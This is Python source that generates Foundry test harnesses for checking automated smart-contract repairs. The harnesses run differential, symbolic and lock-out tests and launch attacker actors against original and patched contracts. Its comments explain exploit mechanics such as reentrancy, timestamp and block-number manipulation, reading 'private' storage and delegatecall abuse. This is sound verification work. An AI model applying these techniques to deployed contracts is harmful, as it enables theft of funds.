    /// return-value check narrows the set of inputs the contract accepts: it reverts
    /// where the original wrapped or silently continued, and that is the repair
    /// working, not a divergence. Asserting `okA == okB` makes the two halves of the
    /// obligation contradict each other for any vulnerability whose adversarial domain
    /// is characterised by *argument values* rather than by a malicious contract --
    /// so a correct `SafeMath` repair failed benign equivalence on every fuzz input
    /// large enough to overflow. It is why `reentrancy` was the only class this ever
    /// worked for: its adversary is an actor, so plain fuzz inputs stay benign.
    ///
    /// What remains forbidden is the other direction. A patch that *succeeds* where the
    /// original reverted has widened the accepted domain, which is how a repair
    /// introduces a vulnerability rather than removing one.
    ///
    /// The degenerate patch -- revert on everything -- is caught before this runs: the
    /// seeded benign workload in `setUp` is asserted to behave identically on both
    /// contracts, so a repair that rejects ordinary traffic never reaches a test.
    function testDiff_{fn}({decl}) public {{
        vm.startPrank(BENIGN);

{value_setup}        vm.recordLogs();
        (bool okA, bytes memory retA) = address(a).call{{{call_opts}}}(
            abi.encodeWithSignature("{sig}"{args}));
        Vm.Log[] memory logsA = vm.getRecordedLogs();

{value_redeal}        vm.recordLogs();
        (bool okB, bytes memory retB) = address(b).call{{{call_opts}}}(
            abi.encodeWithSignature("{sig}"{args}));
        Vm.Log[] memory logsB = vm.getRecordedLogs();

        vm.stopPrank();

{comparisons}
    }}
"""

_ADV_TEST = """    /// The original must fall to the exploit; the patched must survive it.
    /// Actor: {actor}. Derived from: {detector} on {target}
    ///
    /// Actors receive the target's first storage words. `private` is a compile-time
    /// visibility, not confidentiality: every slot is readable on chain, which is
    /// exactly what makes a stored "random" answer guessable. Actors that do not need
    /// them ignore the argument.
    function testAdv_{fn}{suffix}() public {{
        bool exploitedOriginal = _attempt(address(atkA{idx}), address(a));
        assertTrue(exploitedOriginal, "original was not exploitable: repair is vacuous");

        bool exploitedPatched = _attempt(address(atkB{idx}), address(b));
        assertFalse(exploitedPatched, "patched contract remains exploitable");
        // Only the actors that can say answer this; the rest revert or return nothing.
        (bool asked, bytes memory pays) = address(atkB{idx}).call(abi.encodeWithSignature(
            "stillPays(address,uint256[])", address(b), _readSlots(address(b))));
        if (asked && pays.length == 32) {{
            assertTrue(abi.decode(pays, (bool)), "repair stopped paying altogether");
        }}
    }}

"""

_ATTEMPT_HELPER = """
    /// One exploit attempt, then the same attempt under block timestamps of the
    /// adversary's choosing.
    ///
    /// Choosing the timestamp *is* the capability that makes timestamp dependence a
    /// vulnerability -- a proposer picks it within a tolerance, so `now % 15 == 0` is a
    /// condition the adversary arranges rather than waits for. An actor confined to
    /// whatever timestamp the test happened to start at cannot demonstrate that, and
    /// reports every timestamp-dependent contract as un-exploitable.
    ///
    /// Harmless for the other classes: they simply retry and fail the same way. The
    /// window is small because these conditions are modular, not rare.
    /// `atk` is an address, not a typed `Attacker`, so a harness can carry several
    /// actors. A round routinely plans more than one CONDITIONAL repair -- an overflow
    /// guard *and* an owner check on the same function -- and picking one actor for the
    /// round means the other repair's obligation is posed to an actor that cannot
    /// demonstrate it. Ranking the patterns only moved which class lost: promoting
    /// access control fixed that class and took `arithmetic` from 20% to 0%, because
    /// `Overflow.add(uint256)` is genuinely unprotected as well as unchecked.
    function _attempt(address atk, address target) internal returns (bool) {{
        uint256 t0 = block.timestamp;
        uint256 b0 = block.number;
        for (uint256 i = 0; i <= {warp_window}; ++i) {{
            // The adversary chooses *when* to act, and "when" is both clocks. A proposer
            // picks the timestamp within a tolerance and picks the block it produces, so
            // `block.number % 2 == 0` is a condition arranged rather than waited for --
            // SmartBugs' `lottery` pays out on exactly that. Rolling only the timestamp
            // left every block-number lottery reported un-exploitable, and the actor had
            // no other way in: `makeBet()` takes no argument, so there is nothing to
            // guess and the wager-shaped probe finds no entrypoint at all.
            vm.warp(t0 + i);
            vm.roll(b0 + i);
            (bool ok, bytes memory ret) = atk.call(
                abi.encodeWithSignature("attack(address,uint256[])",
                                        target, _readSlots(target)));
            if (ok && ret.length >= 32 && abi.decode(ret, (bool))) {{
                vm.warp(t0);
                vm.roll(b0);
                return true;
            }}
        }}
        vm.warp(t0);
        vm.roll(b0);
        return false;
    }}
"""

_SLOTS_HELPER = """
    /// The target's first storage words, handed to every adversarial actor.
    ///
    /// Defined once here rather than inside the adversarial test: that template renders
    /// once per Slither finding, so a contract with three findings emitted three copies
    /// of this function and the harness failed to compile with "function with same name
    /// and parameter types defined twice". Every single-finding contract compiled, which
    /// is why it survived the fixtures and only broke on real code.
    function _readSlots(address who) internal view returns (uint256[] memory out) {{
        out = new uint256[]({n_hint_slots});
        for (uint256 i = 0; i < {n_hint_slots}; ++i) {{
            out[i] = uint256(vm.load(who, bytes32(i)));
        }}
    }}
"""


_CHECK_TEST = """    /// Symbolic twin of testDiff_{fn}, for tier 3. `halmos` runs functions named
    /// `check_*`; forge runs functions named `test*`. The two prefixes let one harness
    /// carry both obligations without either tool running the other's.
    ///
    /// The caller, the clock and the block are symbolic as well as the arguments. With
    /// only the arguments symbolic the twin ran from one concrete state as the harness
    /// itself, and on `timelock` halmos proved `withdraw()` never succeeds there -- so
    /// "proved equivalent" meant two reverts compared, while the gas rewrite sat on the
    /// success path. With these free, it finds that path (the seeded depositor, a week
    /// later) and the proof covers it.
    ///
    /// Storage and the event log are not compared: a `vm.load` sweep is a cheatcode loop
    /// a solver pays for on every path. This obligation is therefore *weaker* than
    /// testDiff_{fn}'s, which is why tier 3 can refute tier 2 or strengthen it but never
    /// stands in for it.
    function check_Diff_{fn}({sym_decl}) public {{
{sym_env}        vm.prank(sx_caller);
        (bool okA, bytes memory retA) = address(a).call{value}(
            abi.encodeWithSignature("{sig}"{args}));
{redeal}        vm.prank(sx_caller);
        (bool okB, bytes memory retB) = address(b).call{value}(
            abi.encodeWithSignature("{sig}"{args}));

{comparisons}
    }}

    /// Whether `{sig}` can succeed in the original at all, over the same domain as
    /// check_Diff_{fn}. halmos *proving* this means every path reverts, so the twin
    /// compared reverts and established nothing about the code a round changed. A
    /// counterexample here is the outcome wanted: a successful path exists.
    function check_Unreachable_{fn}({sym_decl}) public {{
{sym_env}        vm.prank(sx_caller);
        (bool okA, ) = address(a).call{value}(
            abi.encodeWithSignature("{sig}"{args}));
        assertFalse(okA);
    }}
"""

# The symbolic environment a twin runs in. The bounds keep the solver on plausible values,
# not the proof honest: ten years of clock, a hundred million blocks, a hundred ether.
_CHECK_ENV = """        vm.assume(sx_caller != address(a) && sx_caller != address(b));
        vm.assume(sx_time >= block.timestamp && sx_time <= block.timestamp + 3650 days);
        vm.assume(sx_block >= block.number && sx_block <= block.number + 100_000_000);
        vm.warp(sx_time);
        vm.roll(sx_block);
"""
_CHECK_VALUE = """        vm.assume(sx_value <= 100 ether);
        vm.deal(sx_caller, sx_value);
"""


# ─────────────────────────────────────────────────── the comparison, per policy
#
# These three functions are the whole of what `ComparisonPolicy` means. Before they
# existed the policy was built per round, serialised into `SOLSMITH_COMPARE_POLICY`,
# handed to `forge test` -- and read by nothing, because the assertions were baked into
# the templates above. Five of its six fields defaulted to True and the harness compared
# those things unconditionally, so policy and harness agreed by coincidence and every
# test of either half passed. Only the two flags `for_plan` flips could reveal it, and
# the two patterns that flip them cannot occur on this corpus: `gas.custom_errors`
# requires solc >= 0.8.4 against 142/143 files at 0.4.x, and `gas.bitmap_role_packing`
# needs `multiple_bool_mappings`, which never matched. So no committed number moves --
# but a modern-Solidity corpus would have produced false rejections charged to the
# patcher, since `gas.custom_errors` rewrites revert payloads by construction.


def _strict_comparisons(policy: ComparisonPolicy) -> str:
    """Assertions for a STRICT benign-domain test.

    `if (okA && okB)` rather than the original `if (okA)`: with revert-status comparison
    on, the two are equivalent because `okA == okB` has already been asserted; with it
    off, only the conjunction is sound. The revert-payload branch is new -- `retA`/`retB`
    were compared only on success, so two contracts that both reverted were equivalent
    whatever they reverted *with*, and a patch that changed only a revert reason passed
    invisibly. That is the same shape as the `compare_events` gap: a comparison the
    policy named and the harness never performed.
    """
    out: list[str] = []
    if policy.compare_revert_status:
        out.append('        assertEq(okA, okB, "revert status divergence");')
    if policy.compare_returndata:
        out += ['        if (okA && okB) {',
                '            assertEq(keccak256(retA), keccak256(retB), "returndata divergence");',
                '        }']
    if policy.compare_revert_data:
        out += ['        if (!okA && !okB) {',
                '            assertEq(keccak256(retA), keccak256(retB), "revert payload divergence");',
                '        }']
    if policy.compare_events:
        out.append('        _assertLogsEq(logsA, logsB);')
    if policy.compare_storage:
        out.append('        _assertStorageEq();')
    return "\n".join(out)


def _narrowing_comparisons(policy: ComparisonPolicy) -> str:
    """Assertions for a CONDITIONAL benign-domain test.

    Deliberately no revert-payload comparison. STRICT means the rewrite is invisible, so
    an unchanged revert reason is part of the obligation. CONDITIONAL means the repair is
    *meant* to change behaviour, and a guard that rejects an input earlier and with its
    own message is the repair working -- asserting on the payload there would reject
    every `require`-adding repair that fires on an already-reverting input.
    """
    out: list[str] = []
    if policy.compare_revert_status:
        out.append('        assertFalse(!okA && okB, "repair widened the accepted domain");')
    inner: list[str] = []
    if policy.compare_returndata:
        inner.append('            assertEq(keccak256(retA), keccak256(retB), "returndata divergence");')
    if policy.compare_events:
        inner.append('            _assertLogsEq(logsA, logsB);')
    if policy.compare_storage:
        inner.append('            _assertStorageEq();')
    if inner:
        out += ['        if (okA && okB) {', *inner, '        }']
    return "\n".join(out)


def _check_comparisons(policy: ComparisonPolicy) -> str:
    """Assertions for the symbolic twin.

    Storage and logs stay out for the reason the template already gives -- a `vm.load`
    sweep is a cheatcode loop and forcing a solver through it buys nothing. Revert
    payloads stay out for the same cost reason: hashing symbolic revert data is a
    constraint the solver pays for on every path. A tier that is *weaker* than tier 2 is
    sound here; the report only ever promotes a T3 result over T2 when T3 concludes.
    """
    out: list[str] = []
    if policy.compare_revert_status:
        out.append("        assertEq(okA, okB);")
    if policy.compare_returndata:
        out += ["        if (okA && okB) {",
                "            assertEq(keccak256(retA), keccak256(retB));",
                "        }"]
    return "\n".join(out)


def check_contract(template: str, header: str, fields: dict, twins: str) -> str:
    """The symbolic twins, in a contract of their own beside the differential one.

    They used to sit in the differential contract, and doubled it: on `smart_billions`
    from 115,663 bytes of runtime code to 231,835, about 46M gas to deploy under a 30M
    limit. forge then failed the harness's constructor, no `testDiff_*` ran, and tier 2
    read the silence as equivalence. Rendered from the same template, this contract has
    the same `setUp`; it has no `test*` function, so forge never deploys it, and halmos
    is pointed at it by name (`check_contract_name`).
    """
    if not twins:
        return ""
    full = template.format(**{**fields, "name": check_contract_name(fields["name"]),
                              "diff_tests": "", "check_tests": twins,
                              "storage_helper": _RECEIVE_HELPER + _LOG_HELPER})
    assert full.startswith(header), "template does not begin with its header"
    return "\n" + full[len(header):]


def check_contract_name(harness: str) -> str:
    return f"{harness}Check"


# The most entrypoints one differential contract carries. A harness deploys like any
# contract, under the 30M limit (`scaffold.FOUNDRY_TOML`), at about 216 gas a byte of
# runtime; `SmartBillions`' 35 entrypoints rendered to 174 KB and `PandaCore`'s to 209 KB,
# so forge failed the constructor and none of their 34 rounds ran a test. At roughly 4 KB
# an entrypoint, 16 leaves room for the two contracts' creation code as well.
CHUNK_ENTRYPOINTS = 16


def chunked(template: str, fields: dict, eps: list[Entrypoint],
            mode: EquivalenceMode, policy: ComparisonPolicy,
            limit: int = CHUNK_ENTRYPOINTS) -> str:
    """The differential contract, split by entrypoint when one would not deploy.

    Each chunk is the same contract -- `setUp`, seeds, actors, helpers -- carrying the
    benign and lock-out tests of its own entrypoints, so every test runs from the state
    it would have unsplit. Not the same fuzz inputs: forge seeds its dictionary partly
    from the test contract's own bytecode. The adversarial tests are contract-wide and
    go in the first chunk.
    Not raising the gas limit instead: the actors spend whatever a test is given --
    `SmartBillions`' used 96.9M of 100M -- so their verdicts would move with it.
    """
    if len(eps) <= limit:
        return template.format(**fields)
    n = -(-len(eps) // limit)
    size = -(-len(eps) // n)
    out = []
    for i in range(n):
        part = {**fields, "diff_tests": render_diff_tests(
            eps[i * size:(i + 1) * size], mode, policy, seeded=eps)}
        if i:
            part["name"] = f"{fields['name']}{i}"
            if "adv_tests" in part:
                part["adv_tests"] = ""
        full = template.format(**part)
        # Later chunks share the first one's file header and imports.
        out.append(full if not i else "\n" + full[full.index(_GENERATED):])
    return "".join(out)


# The first line of every differential template after its header.
_GENERATED = "/// Auto-generated by SolSmith."


def render_check_tests(eps: list[Entrypoint],
                       policy: ComparisonPolicy | None = None) -> str:
    """Symbolic obligations, two per fuzzable entrypoint: the twin and its reachability."""
    comparisons = _check_comparisons(policy or ComparisonPolicy())
    out = []
    for e in eps:
        env = ["address sx_caller", "uint256 sx_time", "uint256 sx_block"]
        if e.is_payable:
            env.append("uint256 sx_value")
        out.append(_CHECK_TEST.format(
            fn=e.name, sig=e.sig, args=e.call_args, comparisons=comparisons,
            sym_decl=", ".join(env + ([e.decl] if e.decl else [])),
            sym_env=_CHECK_ENV + (_CHECK_VALUE if e.is_payable else "") + _not_the_pair(e),
            # Dealt again before the patch's call, so both see the same caller balance.
            redeal=_CHECK_VALUE.splitlines(keepends=True)[1] if e.is_payable else "",
            value="{value: sx_value}" if e.is_payable else ""))
    return "\n".join(out)


def select_attackers(findings: list[dict] | None, pattern_ids: list[str] | None,
                     **kw) -> list[tuple[str, str]]:
    """Every distinct actor the plan calls for, as (contract name, source).

    A round routinely plans more than one CONDITIONAL repair -- an overflow guard *and*
    an owner check on the same function -- and one actor per harness means the other
    repair's obligation is posed to an actor that cannot demonstrate it. Ranking the
    patterns only moves which class loses: promoting access control fixed that class and
    took `arithmetic` from 20% to 0%, because `Overflow.add(uint256)` is genuinely
    unprotected as well as unchecked.

    Emitting one actor per mapped pattern removes the choice. The obligation is
    existential -- *some* adversarial input distinguishes the contracts -- so it is
    discharged if any actor demonstrates it, which is exactly how `adv_seen` already
    aggregates the per-actor tests.
    """
    ranked = sorted({p for p in (pattern_ids or []) if p in ATTACKER_BY_PATTERN},
                    key=lambda p: ACTOR_PRIORITY.index(p) if p in ACTOR_PRIORITY
                    else len(ACTOR_PRIORITY))
    seen: list[str] = []
    for pid in ranked:
        for body in ATTACKER_BY_PATTERN[pid]:
            if body not in seen:
                seen.append(body)
    if not seen:
        seen.append(select_attacker(findings, pattern_ids=None, **kw))
        return [("Attacker0", _rendered_actor(seen[0], 0, **kw))]
    return [(f"Attacker{i}", _rendered_actor(body, i, **kw))
            for i, body in enumerate(seen)]


def _rendered_actor(body: str, index: int, **kw) -> str:
    """Substitute an actor's placeholders and give it a unique contract name."""
    src = select_attacker(None, _preselected=body, **kw)
    return src.replace("contract Attacker {", f"contract Attacker{index} {{")


def join_actors(sources: list[str]) -> str:
    """One file holding every actor, with a single licence header and pragma.

    Each actor template carries its own `_ATTACKER_HEADER`, so concatenating two of them
    produces a file solc rejects outright: "Multiple SPDX license identifiers found".
    The header is kept from the first and stripped from the rest.
    """
    if not sources:
        return ""
    out = [sources[0].rstrip()]
    for src in sources[1:]:
        body = "\n".join(ln for ln in src.splitlines()
                          if not ln.startswith(("// SPDX-License-Identifier",
                                                "pragma solidity")))
        out.append(body.strip())
    return "\n\n".join(out) + "\n"


def render_actor_fields(n: int) -> str:
    fields = "".join(f"    Attacker{i} internal atkA{i};\n"
                     f"    Attacker{i} internal atkB{i};\n" for i in range(n))
    return fields + "\n" + render_mirrored(n)


def render_mirrored(n_actors: int) -> str:
    """`_mirrored`, over the pair and each side's attackers (`_not_the_pair`)."""
    sides = ["a", "b"] + [f"atk{s}{i}" for i in range(n_actors) for s in "AB"]
    return ("    /// Addresses that are a different thing on each side: the original, the patch,\n"
            "    /// and each one's attacker. An argument naming one is not the same input to\n"
            "    /// both calls.\n"
            "    function _mirrored(address p) internal view returns (bool) {\n"
            "        return " + "\n            || ".join(f"p == address({x})" for x in sides)
            + ";\n    }\n")


def render_actor_init(n: int) -> str:
    out = []
    for i in range(n):
        out.append(f"        atkA{i} = new Attacker{i}();\n"
                   f"        atkB{i} = new Attacker{i}();\n"
                   f"        vm.deal(address(atkA{i}), 100 ether);\n"
                   f"        vm.deal(address(atkB{i}), 100 ether);\n")
    return "".join(out)


def group_adversarial_cases(findings: list[dict] | None, fallback_target: str = "",
                            pattern_ids: list[str] | None = None) -> dict[str, dict]:
    """One adversarial case per function, from the findings or from the repair itself.

    One test per *function*, not per finding: Slither reports `reentrancy-eth`,
    `reentrancy-events` and `low-level-calls` for a single bad `claim()`, and the harness
    carries one actor, so per-finding rendering emitted byte-identical bodies under
    duplicate names.

    The fallback matters more. The adversarial test used to be emitted only when a
    finding *named the function under repair*, which quietly makes the existential
    obligation conditional on a third-party detector having an opinion. Slither ships no
    integer-overflow detector for solc 0.4.x, so on the whole SmartBugs `arithmetic`
    class no `testAdv_` was generated at all -- and a missing test cannot pass, so every
    repair was recorded as "exploit not closed". The reason read as *the repair is
    vacuous* when it meant *nobody asked*.

    The plan is the statement of intent, and a CONDITIONAL pattern is precisely the claim
    that some adversarial input distinguishes the two contracts. So when a repair is
    planned for a function and no finding names it, the obligation is still posed, with
    the pattern recorded as its provenance.
    """
    grouped: dict[str, dict] = {}
    for f in findings or []:
        facts = finding_facts(f)
        slot = grouped.setdefault(facts["fn"], {**facts, "detectors": []})
        if facts["detector"] not in slot["detectors"]:
            slot["detectors"].append(facts["detector"])
    if not grouped and fallback_target:
        fn = re.sub(r"\W", "_", fallback_target) or "repair"
        grouped[fn] = {"fn": fn, "target": fallback_target,
                       "detectors": list(pattern_ids or []) or ["planned repair"]}
    return grouped


def render_diff_tests(eps: list[Entrypoint], mode: EquivalenceMode | None = None,
                      policy: ComparisonPolicy | None = None,
                      seeded: list[Entrypoint] | None = None) -> str:
    """Benign-domain tests, with the relation the mode calls for.

    STRICT is a true equivalence: the rewrite is supposed to be invisible, so revert
    status must match exactly. CONDITIONAL is not, and treating it as one is a category
    error -- the repair is *meant* to change behaviour on the adversarial input, and for
    most vulnerability classes that input is an ordinary argument value.
    """
    conditional = mode is EquivalenceMode.CONDITIONAL
    template = _DIFF_TEST_NARROWING if conditional else _DIFF_TEST
    policy = policy or ComparisonPolicy()
    comparisons = (_narrowing_comparisons(policy) if conditional
                   else _strict_comparisons(policy))
    tests = "\n".join(
        template.format(fn=e.name, sig=e.sig, args=e.call_args, comparisons=comparisons,
                        **_test_slots(e))
        for e in eps
    )
    # Only CONDITIONAL narrows, so only CONDITIONAL can lock a caller out unseen: STRICT
    # already demands identical revert status on every fuzzed input.
    return tests + render_lockout_tests(eps, seeded) if conditional else tests


def _test_slots(e: Entrypoint) -> dict:
    """One entrypoint's slots in a differential test: its value, then its arguments."""
    slots = _value_fuzzing(e)
    slots["value_setup"] = _not_the_pair(e) + slots["value_setup"]
    return slots


def _not_the_pair(e: Entrypoint) -> str:
    """Assumptions keeping each address argument off the pair under test and its actors.

    The fuzzer draws addresses from the state it can see, the deployed pair included. On
    `daoPOLSKAtokens.approveAndCall` it passed the *original's* address as `_spender`, so
    the original called itself while the patch called the original -- whose fallback then
    logged a different `msg.sender` -- and the two calls compared were not the same input
    at all. `SmartBillions.transfer` pays the owner when `_to == address(this)`, so the
    same draw took that branch in the original and not in the patch. Either read as an
    event-topic divergence in whichever rounds' fuzz campaigns happened to draw it.

    The attackers are mirrored the same way -- `atkA0` is credited in the original's
    balance mapping, `atkB0` in the patch's -- so `EtherBank.getBalance(atkB0)` returned
    0 from one and 10 ether from the other. Excluding the pair alone shifted the fuzz
    sequence onto that draw: two rounds that had held became benign divergences.

    Excluded rather than mirrored (`address(b)` in the patch's call): mirroring keeps the
    input class, but every comparison would then have to equate the two addresses
    wherever they surface, as `_sameChild` does for the contracts each one creates.
    """
    return "".join(f"        vm.assume(!_mirrored({_local(n)}));\n"
                   for t, n in e.params if t in ("address", "address payable"))


# The most a differential test sends with a payable call, and what the caller holds before
# each of the two calls -- re-dealt, so the patch's call does not see a balance the
# original's call already spent.
DIFF_VALUE_MAX_ETHER = 50
_VALUE_SETUP = (f"        sx_value = bound(sx_value, 0, {DIFF_VALUE_MAX_ETHER} ether);\n"
                "        vm.deal(BENIGN, 100 ether);\n")


def _value_fuzzing(e: Entrypoint) -> dict:
    """What a payable entrypoint's differential test adds: a fuzzed `msg.value`.

    Every differential call used to send nothing, so for a payable function only its
    `msg.value == 0` behaviour was ever compared. `smart_billions`'s gas-only rewrite of
    `playSystem` cached `hashNext` above the branch that advances it; every paying bet then
    recorded and returned the stale value (103 against 0, replayed on forge), and tier 2
    accepted it because that branch opens only when `msg.value > 0`. Tier 3, whose twin
    already took a symbolic value, refuted it. 37 of the rule library's accepted rounds
    and 45 of the model's targeted a payable function.
    """
    if not e.is_payable:
        return dict(decl=e.decl, call_opts="gas: CALL_GAS", value_setup="",
                    value_redeal="")
    return dict(decl=", ".join(d for d in (e.decl, "uint256 sx_value") if d),
                call_opts="value: sx_value, gas: CALL_GAS",
                value_setup=_VALUE_SETUP,
                value_redeal=_VALUE_SETUP.splitlines(keepends=True)[1])


# The ether each payable no-argument entrypoint is seeded with by `render_seed_calls`, on
# BENIGN's behalf. A lock-out probe has to discount it: an honest user withdrawing their
# own seeded deposit gets money back, and without the discount that reads as "paid the
# caller more than it put in" and licenses exactly the lock-out the probe exists to catch.
SEED_AMOUNT_ETHER = 20

_LOCKOUT_TEST = """    /// No honest caller locked out of `{sig}`.
    ///
    /// testDiff_{fn}'s narrowing relation lets a repair refuse inputs the original
    /// accepted, because that is what a guard does -- and taken alone it also lets a
    /// repair refuse *everyone*. An owner check the model added to a user's own
    /// withdrawal passed it, and passed the adversarial half too, since a lock-out stops
    /// the attacker as well (Vault, 2026-09-28). So one ordinary call is made as an
    /// ordinary user, and if the original serves it, the patch must too -- unless
    /// serving it was itself the vulnerability (`_privilegedEffect`).
    function testDiffLockout_{name}() public {{
        bytes32[8] memory slots = _slotsOf(address(a));
        uint256 held = address(a).balance;
        uint256 mine = BENIGN.balance;
        vm.startStateDiffRecording();
        vm.prank(BENIGN);
        (bool okA, ) = address(a).call{{value: {value}, gas: CALL_GAS}}(
            abi.encodeWithSignature("{sig}"{args}));
        bool delegated = _delegatedToCaller(vm.stopAndReturnStateDiff());
        if (!okA || delegated
                || _privilegedEffect(address(a), slots, held, mine, {value}, {stake})) {{
            return;
        }}
        vm.prank(BENIGN);
        (bool okB, ) = address(b).call{{value: {value}, gas: CALL_GAS}}(
            abi.encodeWithSignature("{sig}"{args}));
        assertTrue(okB, "repair locked an honest caller out");
    }}
"""

_LOCKOUT_HELPER = """
    /// Whether an ordinary user's call just did something only a privileged caller should.
    ///
    /// The four consequences the access-control actor counts as an exploit, judged on the
    /// honest user instead: the contract destroyed or emptied, the caller paid out more
    /// than it ever put in, or the caller's address written into one of the first storage
    /// words -- a role taken. Where an ordinary call does any of these, the function is an
    /// unprotected privileged one and refusing ordinary callers is the repair, not a
    /// lock-out. The licence is read off the original's behaviour, never off the plan, so
    /// an owner check is not excused by having been planned as access control.
    function _privilegedEffect(address t, bytes32[8] memory slotsBefore, uint256 heldBefore,
                               uint256 balanceBefore, uint256 sent, uint256 stake)
        internal view returns (bool)
    {
        if (t.code.length == 0) return true;
        if (heldBefore > 0 && t.balance == 0) return true;
        if (BENIGN.balance + sent > balanceBefore + stake) return true;
        bytes32 me = bytes32(uint256(uint160(BENIGN)));
        for (uint256 i = 0; i < 8; ++i) {
            bytes32 now_ = vm.load(t, bytes32(i));
            if (now_ == me && slotsBefore[i] != me) return true;
            // Wrapped: a small word became one at or above 2**255 on an ordinary call
            // with small arguments. That is an underflow -- `bonusCodes.length--` on an
            // empty array, which is how an arbitrary-write contract reaches every slot --
            // and refusing the call is the repair, not a lock-out.
            if (uint256(slotsBefore[i]) < 2**128 && uint256(now_) >= 2**255) return true;
        }
        return false;
    }

    function _slotsOf(address t) internal view returns (bytes32[8] memory out) {
        for (uint256 i = 0; i < 8; ++i) out[i] = vm.load(t, bytes32(i));
    }

    /// Whether the call `delegatecall`ed into the address its caller passed in -- code of
    /// the caller's choosing run against this contract's storage. `Proxy.forward` does
    /// exactly that and writes nothing itself, so none of the consequences above shows on
    /// an ordinary call, and an owner check on it read as a lock-out. Exact: a delegate
    /// to the contract's own library is a different address and does not count.
    function _delegatedToCaller(VmSafe.AccountAccess[] memory acc)
        internal pure returns (bool)
    {
        for (uint256 i = 0; i < acc.length; ++i) {
            if (acc[i].kind == VmSafe.AccountAccessKind.DelegateCall
                    && acc[i].account == BENIGN && !acc[i].reverted) {
                return true;
            }
        }
        return false;
    }
"""


def _ordinary_arg(solidity_type: str) -> str:
    """An argument an honest user plausibly sends: small, valid, and about themselves.

    Small on purpose. The probe asks whether the patch still *serves* an ordinary call,
    and a correct overflow or bounds repair refuses only extreme values -- 1 is not one.
    Addresses are the caller's own, which is also what makes a `changeOwner(address)`
    call register as the role-taking it is.
    """
    t = solidity_type.strip()
    if t.endswith("[]"):
        return f"new {t}(0)"
    if t.startswith("address"):
        return "BENIGN"
    if t.startswith(("uint", "int")):
        return "1"
    if t == "bool":
        return "true"
    if t == "string":
        return '""'
    if t == "bytes":
        return 'hex""'
    return f"{t}(0)"


def render_lockout_tests(eps: list[Entrypoint],
                         seeded: list[Entrypoint] | None = None) -> str:
    """One `testDiffLockout_` per entrypoint, plus the helpers they share.

    Named `testDiff*` so the verifier counts a failure against the benign half with no
    change to how verdicts are read. Names are de-duplicated: overloads share a name, and
    unlike `testDiff_{fn}(params)` these take no parameters, so two would be the same
    definition and the harness would not compile.

    `seeded` is every entrypoint, when `eps` is one chunk of them (`chunked`): the stake
    is what the whole seeded workload paid in, and the names are the unchunked ones.
    """
    if not eps:
        return ""
    seeded = seeded or eps
    stake = sum(1 for e in seeded if e.is_payable and not e.params) * SEED_AMOUNT_ETHER
    seen: dict[str, int] = {}
    names: dict[int, str] = {}
    for e in seeded:
        n = seen.get(e.name, 0)
        seen[e.name] = n + 1
        names[id(e)] = e.name if n == 0 else f"{e.name}_{n}"
    out = []
    for e in eps:
        out.append(_LOCKOUT_TEST.format(
            name=names[id(e)], fn=e.name, sig=e.sig,
            args="".join(f", {_ordinary_arg(t)}" for t, _ in e.params),
            value="1 ether" if e.is_payable else "0",
            stake=f"{stake} ether"))
    return "\n" + "\n".join(out) + _LOCKOUT_HELPER


# Runtime that returns 32 zero bytes and succeeds, whatever it is called with. Enough to
# satisfy a void call and a call decoding one word, which covers the loggers, registries
# and price feeds contracts of this era reference.
#   PUSH1 0x20  PUSH1 0x00  RETURN
_PERMISSIVE_STUB = "60206000f3"

_ADDRESS_LITERAL = re.compile(r"0x[0-9a-fA-F]{40}")


def external_addresses(source: str) -> list[str]:
    """Hardcoded contract addresses the source refers to.

    Real contracts point at other deployed contracts by literal address, and on a fresh
    chain those are empty. Foundry reverts a typed call to an address with no code, so
    the *funding* call fails before an exploit can even begin -- on SmartBugs'
    `ACCURAL_DEPOSIT` the trace is `Deposit{value: 1 ether}` reverting with "call to
    non-contract address", and the actor then reports the contract un-exploitable.

    Every such address gets permissive code etched at it, so the contract under test can
    run in isolation. That is a deliberate over-approximation: it assumes the dependency
    cooperates, which is the right default when the question is whether *this* contract
    can be drained.
    """
    seen: list[str] = []
    for addr in _ADDRESS_LITERAL.findall(source):
        if int(addr, 16) == 0:
            continue                     # address(0) is a sentinel, not a dependency
        if addr not in seen:
            seen.append(addr)
    return seen


def render_etch_calls(source: str) -> str:
    """Etch permissive code at each hardcoded dependency address.

    Addresses go in as a `bytes20` hex literal rather than an address literal. Solidity
    rejects a 40-hex-digit literal that is not EIP-55 checksummed, and the addresses
    found in real source frequently are not -- so copying them through verbatim turns a
    dependency stub into a compile error. A hex string literal carries no checksum rule.
    """
    # address(0) always, because the commonest unset dependency is not a literal at all.
    # `LogFile Log;` with a `SetLogFile(address)` setter is zero on a fresh chain, and a
    # typed call to an address with no code reverts -- so `Deposit()` reverts, the
    # attacker cannot even fund itself, and every round on the contract is undecided.
    # SmartBugs' PERSONAL_BANK family is exactly this shape and it is 49 of the 85
    # reentrancy rounds. Both contracts are etched identically, so the differential
    # comparison stays fair; the alternative is comparing two contracts that do nothing.
    out = [f'        vm.etch(address(0), hex"{_PERMISSIVE_STUB}");\n']
    out += [
        f'        vm.etch(address(bytes20(hex"{addr[2:]}")), hex"{_PERMISSIVE_STUB}");\n'
        for addr in external_addresses(source)
    ]
    return "".join(out)


def balance_mapping_slots(contract) -> list[int]:
    """Storage slots holding a `mapping(address => uint)`, in declaration order.

    Mappings occupy a whole slot each and are never packed, so declaration order is the
    slot index for any contract whose earlier variables are also whole-slot -- which
    covers the shapes here. Returning a best-effort list is deliberate: seeding a slot
    that turns out to hold something else is harmless, because both contracts are seeded
    identically and the comparison is differential.
    """
    if contract is None:
        return []
    out: list[int] = []
    for i, v in enumerate(getattr(contract, "storage_variables_ordered", []) or []):
        t = str(v.type).replace(" ", "")
        if t.startswith("mapping(address=>uint"):
            out.append(i)
    return out


def has_funding_path(eps: list[Entrypoint]) -> bool:
    """Whether the contract offers any way to pay money in through its ABI."""
    return any(e.is_payable and not e.is_view for e in eps)


def render_balance_seeds(contract, n_actors: int, eps: list[Entrypoint] | None = None,
                        bytecode: bool = False, amount: str = "1 ether") -> str:
    """Make each attacker an existing depositor, by writing the balance directly.

    Some contracts offer no way to acquire a balance at all. `Reentrancy_insecure` has
    only `withdrawBalance()`, and `EtherBank.addToBalance()` is not marked `payable`, so
    under 0.4.0 and later it rejects ether outright. The actor deposits, gets nothing,
    withdraws nothing, and the round is recorded as the exploit being unreachable -- when
    the real precondition is simply that the attacker already had money in the contract,
    which is what every victim of these bugs did.

    `vm.store` writes the balance where a deposit would have. The mapping slot for a key
    is `keccak256(abi.encode(key, slot))`, which is Solidity's own layout rule.

    Less than the contract holds, on purpose: credited its whole 10 ether, an actor's
    first withdrawal emptied the contract, the nested one failed, and there was nobody
    else's money for reentrancy to take.
    """
